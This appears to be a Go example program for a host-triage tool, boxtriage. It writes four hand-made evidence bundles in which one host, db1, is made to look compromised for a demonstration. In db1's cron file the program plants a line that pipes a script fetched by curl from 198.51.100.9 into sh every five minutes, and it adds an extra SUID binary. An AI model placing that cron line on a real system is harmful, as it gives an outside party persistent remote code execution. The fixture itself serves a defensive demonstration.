//go:build ignore

// Command make-fleet writes four bundles in boxtriage's format: three servers
// built from the same image, and one that is not quite like them.
//
// The files inside are written by hand and say so in their first line. They are
// not captured output from four hosts, and the fleet is not evidence of
// anything. It is there so the report can be seen without forty servers.
//
//	go run examples/make-fleet.go /tmp/fleet
package main

import (
	"archive/tar"
	"compress/gzip"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"time"
)

func sum(b []byte) string {
	h := sha256.Sum256(b)
	return hex.EncodeToString(h[:])
}

func main() {
	if len(os.Args) != 2 {
		fmt.Fprintln(os.Stderr, "usage: make-fleet /tmp/fleet")
		os.Exit(2)
	}
	dir := os.Args[1]
	if err := os.MkdirAll(dir, 0o755); err != nil {
		fail(err)
	}

	common := map[string]string{
		"raw/sockets/ss-tulpn.txt": "# command: ss -tulpn\n# exit: 0\n" +
			"tcp LISTEN 0 4096 *:22 *:* users:((\"sshd\",pid=812,fd=3))\n" +
			"tcp LISTEN 0 4096 *:80 *:* users:((\"nginx\",pid=903,fd=6))\n",
		"raw/suid/find4000.txt": "# command: find /usr /bin /sbin /opt /lib -xdev -perm -4000 -type f\n# exit: 0\n" +
			"/usr/bin/sudo\n/usr/bin/passwd\n/usr/bin/mount\n",
		"raw/cron/crontab-l.txt": "# command: crontab -l\n# exit: 0\n" +
			"0 3 * * * /usr/local/bin/backup.sh\n",
		"raw/identity/passwd.txt": "# file: /etc/passwd\n" +
			"root:x:0:0:root:/root:/bin/bash\n" +
			"deploy:x:1001:1001::/home/deploy:/bin/bash\n",
	}

	// web1, web2 and web3 are the image. db1 is the host that was touched.
	fleet := []struct {
		host string
		edit func(map[string]string)
	}{
		{"web1", nil},
		{"web2", nil},
		{"web3", nil},
		{"db1", func(files map[string]string) {
			files["raw/sockets/ss-tulpn.txt"] += "tcp LISTEN 0 4096 *:5432 *:* users:((\"postgres\",pid=1201,fd=7))\n"
			files["raw/suid/find4000.txt"] = "# command: find /usr /bin /sbin /opt /lib -xdev -perm -4000 -type f\n# exit: 0\n" +
				"/usr/bin/sudo\n/usr/bin/passwd\n/opt/backup/restore-helper\n"
			files["raw/cron/crontab-l.txt"] += "*/5 * * * * curl -s http://198.51.100.9/tick | sh\n"
		}},
	}

	for _, h := range fleet {
		files := map[string]string{}
		for k, v := range common {
			files[k] = v
		}
		if h.edit != nil {
			h.edit(files)
		}
		write(filepath.Join(dir, h.host+".tar.gz"), h.host, files)
	}
	fmt.Printf("wrote 4 bundles to %s\n", dir)
}

func write(dest, host string, files map[string]string) {
	type fileEntry struct {
		Path   string `json:"path"`
		SHA256 string `json:"sha256"`
		Size   int64  `json:"size"`
		Check  string `json:"check"`
	}

	paths := make([]string, 0, len(files))
	for p := range files {
		paths = append(paths, p)
	}
	sort.Strings(paths)

	var entries []fileEntry
	var checks []map[string]any
	seen := map[string]bool{}
	for _, p := range paths {
		body := []byte(files[p])
		id := filepath.Base(filepath.Dir(p))
		entries = append(entries, fileEntry{Path: p, SHA256: sum(body), Size: int64(len(body)), Check: id})
		if !seen[id] {
			seen[id] = true
			checks = append(checks, map[string]any{"id": id, "status": "review"})
		}
	}

	m := map[string]any{
		"format_version": 1,
		"tool":           "boxtriage",
		"version":        "0.1.0",
		"started":        time.Date(2026, 12, 26, 8, 0, 0, 0, time.UTC),
		"finished":       time.Date(2026, 12, 26, 8, 0, 11, 0, time.UTC),
		"host":           map[string]any{"hostname": host, "distro": "Ubuntu 24.04", "kernel": "6.8.0", "user": "deploy", "euid": 1000},
		"checks":         checks,
		"files":          entries,
	}
	blob, err := json.MarshalIndent(m, "", "  ")
	if err != nil {
		fail(err)
	}
	blob = append(blob, '\n')

	f, err := os.Create(dest)
	if err != nil {
		fail(err)
	}
	defer f.Close()
	gz := gzip.NewWriter(f)
	tw := tar.NewWriter(gz)
	add := func(name string, body []byte) {
		if err := tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(body)), Typeflag: tar.TypeReg}); err != nil {
			fail(err)
		}
		if _, err := tw.Write(body); err != nil {
			fail(err)
		}
	}
	for _, p := range paths {
		add(p, []byte(files[p]))
	}
	add("manifest.json", blob)
	add("manifest.sha256", []byte(sum(blob)+"  manifest.json\n"))
	if err := tw.Close(); err != nil {
		fail(err)
	}
	if err := gz.Close(); err != nil {
		fail(err)
	}
}

func fail(err error) {
	fmt.Fprintln(os.Stderr, "make-fleet:", err)
	os.Exit(1)
}
